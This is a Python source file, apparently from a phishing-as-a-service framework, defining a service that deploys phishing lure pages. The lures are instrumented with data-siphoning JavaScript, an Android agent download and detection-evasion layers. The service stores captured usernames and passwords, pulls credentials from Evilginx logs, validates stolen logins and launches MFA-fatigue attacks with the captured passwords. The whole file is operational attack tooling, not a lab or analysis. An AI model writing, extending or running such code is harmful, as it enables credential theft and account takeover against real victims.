"""
Phishing Application Service: Orchestrates phishing campaigns and lures.
"""
import logging
from typing import Dict, Any, List, Optional
from pathlib import Path
from src.domain.phishing.phishing_domain import CerberusValidator, HydraEngine, ZeusEngine
from src.domain.phishing.instrumentation import LureInstrumenter

class PhishingService:
    """
    Application Service to orchestrate phishing operations.
    Follows DDD principles by delegating domain logic to domain services.
    """
    
    def __init__(self, cerberus: CerberusValidator, hydra: HydraEngine, zeus: ZeusEngine, instrumenter: LureInstrumenter):
        self.cerberus = cerberus
        self.hydra = hydra
        self.zeus = zeus
        self.instrumenter = instrumenter
        self.active_lures: List[Dict[str, str]] = []
        self.captured_credentials: List[Dict[str, Any]] = []
        self.ragnarok_extractions: List[Dict[str, Any]] = []
        self.active_mission: Dict[str, Any] = {
            "status": "idle",
            "lure_url": None,
            "target_url": None
        }

    def set_mission_state(self, status: str, lure_url: str = None, target_url: str = None):
        """Updates the global mission state for persistence across sessions."""
        if status: self.active_mission["status"] = status
        if lure_url: self.active_mission["lure_url"] = lure_url
        if target_url: self.active_mission["target_url"] = target_url
        logging.info(f"[*] PhishingService: Mission state updated to {status} (Lure: {lure_url})")

    def get_mission_state(self) -> Dict[str, Any]:
        """Returns the current active mission state."""
        return self.active_mission

    def add_ragnarok_extraction(self, extraction: Dict[str, Any]):
        """Stores an autonomous extraction from Project RAGNAROK."""
        from datetime import datetime
        if "ts" not in extraction:
            extraction["ts"] = datetime.now().isoformat()
        self.ragnarok_extractions.append(extraction)
        logging.info(f"[+] ⚡️ PhishingService: Autonomous extraction stored.")

    def deploy_custom_lure(self, html: str, bypass_instance: Any) -> str:
        """
        Orchestrates the instrumentation and deployment of a custom lure.
        
        Args:
            html: Raw HTML content.
            bypass_instance: Instance of BypassService to apply structural evasion.
            
        Returns:
            The URL of the deployed lure.
        """
        logging.info("[*] 🚀 PhishingService: Deploying custom lure...")
        
        # 1. Standard Instrumentation (Domain Layer)
        from src.application.hub import hub # Local import to avoid cycle
        ragnarok_payload = None
        if hub.config.get("ragnarok_enabled", False):
            # Generate the callback URL (usually our own API)
            callback_url = "/api/phisher/ragnarok/siphon"
            ragnarok_payload = hub.ragnarok.generate_siphon_js(callback_url)
            
            # If Android Intercept is also enabled
            if hub.config.get("ragnarok_android_intercept", False):
                download_url = "/api/phisher/ragnarok/android/agent"
                ragnarok_payload += hub.ragnarok.generate_android_lure(download_url)
                
        instrumented = self.instrumenter.instrument(html, ragnarok_payload=ragnarok_payload)
        
        # 2. Bypass Instrumentation (Orchestrated)
        # Note: We pass bypass_instance from hub to avoid circular dependencies
        from src.application.hub import hub # Local import if needed
        use_phantom = hub.config.get("ghost_dom_enabled", False)
        use_titan = hub.config.get("titan_mode_enabled", False)
        
        final_html = bypass_instance.instrument_lure(
            instrumented,
            use_phantom=use_phantom,
            use_titan=use_titan,
            use_randomization=use_phantom or use_titan
        )
        
        # 3. OVERLORD PhaaS Instrumentation (Application Layer)
        final_html = hub.overlord.instrument_phaas_lure(final_html, hub.config.all_settings)
        
        # 4. PROJECT APEX: Cognitive Warfare (Application Layer)
        final_html = hub.apex.apply_apex_tactics(final_html, hub.config.all_settings)
        
        # 5. Persistence (Infrastructure concern handled in Application Layer)
        base_path = Path(__file__).parent.parent.parent
        for folder in ['public', 'dist']:
            target = base_path / 'src' / 'web' / 'client' / folder / 'custom_lure.html'
            if target.parent.exists():
                with open(target, 'w', encoding='utf-8') as f:
                    f.write(final_html)
        
        lure_url = "/custom_lure.html"
        self.set_mission_state("active", lure_url=lure_url)
        return lure_url

    def capture_credential(self, username: str, password: str, source: str = "UNKNOWN") -> None:
        """Stores a captured credential."""
        from datetime import datetime
        self.captured_credentials.append({
            "username": username,
            "password": password,
            "source": source,
            "captured_at": datetime.now().isoformat()
        })
        logging.info(f"[+] 💰 PhishingService: Captured creds for {username} from {source}")

    def get_captured_credentials(self) -> List[Dict[str, Any]]:
        """Retrieves all captured credentials (from memory and Evilginx JSON)."""
        import json
        from datetime import datetime
        
        # 1. Fetch from memory
        creds = list(self.captured_credentials)
        
        # 2. Fetch from Evilginx logs (on VPS)
        app_base = Path(__file__).parent.parent.parent
        creds_file = app_base / "evilginx2" / "build" / "log" / "captured_creds.json"
        
        if creds_file.exists():
            try:
                with open(creds_file, 'r') as f:
                    file_creds = json.load(f)
                    # Convert file format to dashboard format if needed
                    for fc in file_creds:
                        # Deduplication: Check if already in creds (simplified by username/password/source)
                        exists = any(
                            c.get("username") == fc.get("username") and 
                            c.get("password") == fc.get("password") and
                            c.get("source") == fc.get("source")
                            for c in creds
                        )
                        if not exists:
                            creds.append({
                                "username": fc.get("username"),
                                "password": fc.get("password"),
                                "source": fc.get("source", "evilginx"),
                                "type": "credential",
                                "timestamp": fc.get("timestamp") or datetime.now().isoformat(),
                                "captured_at": fc.get("timestamp") or datetime.now().isoformat()
                            })
            except Exception as e:
                logging.error(f"[-] PhishingService: Error reading creds file: {e}")

        # Sort by timestamp (newest first)
        creds.sort(key=lambda x: x.get("captured_at", ""), reverse=True)
        return creds

    def validate_creds(self, username: str, password: str) -> Dict[str, str]:
        """Validates credentials via Cerberus domain service."""
        logging.info(f"[*] PhishingService: Requesting validation for {username}")
        return self.cerberus.validate(username, password)

    def start_zeus_attack(self, target: str, type: str) -> bool:
        """Launches a Zeus MFA fatigue attack."""
        attack_id = target # Use target as ID for easy frontend lookup
        
        # We need a password for Zeus to "fatigue" the login
        # Usually we use the most recently captured password for this target
        password = "PASSWORD_STUB"
        for cred in reversed(self.captured_credentials):
            if cred["username"] == target:
                password = cred["password"]
                break
                
        logging.info(f"[*] PhishingService: Launching Zeus attack on {target}")
        return self.zeus.start_attack(attack_id, target, password, type)

    def stop_zeus_attack(self, target: str) -> bool:
        """Stops a running Zeus attack."""
        logging.info(f"[*] PhishingService: Stopping Zeus attack on {target}")
        return self.zeus.stop_attack(target)

    def get_campaign_status(self) -> Dict[str, Any]:
        """Provides a unified view of all phishing activities."""
        return {
            "zeus_attacks": self.zeus.get_status(),
            "hydra_health": self.hydra.check_health(),
            "active_lures_count": len(self.active_lures),
            "total_captured": len(self.captured_credentials)
        }
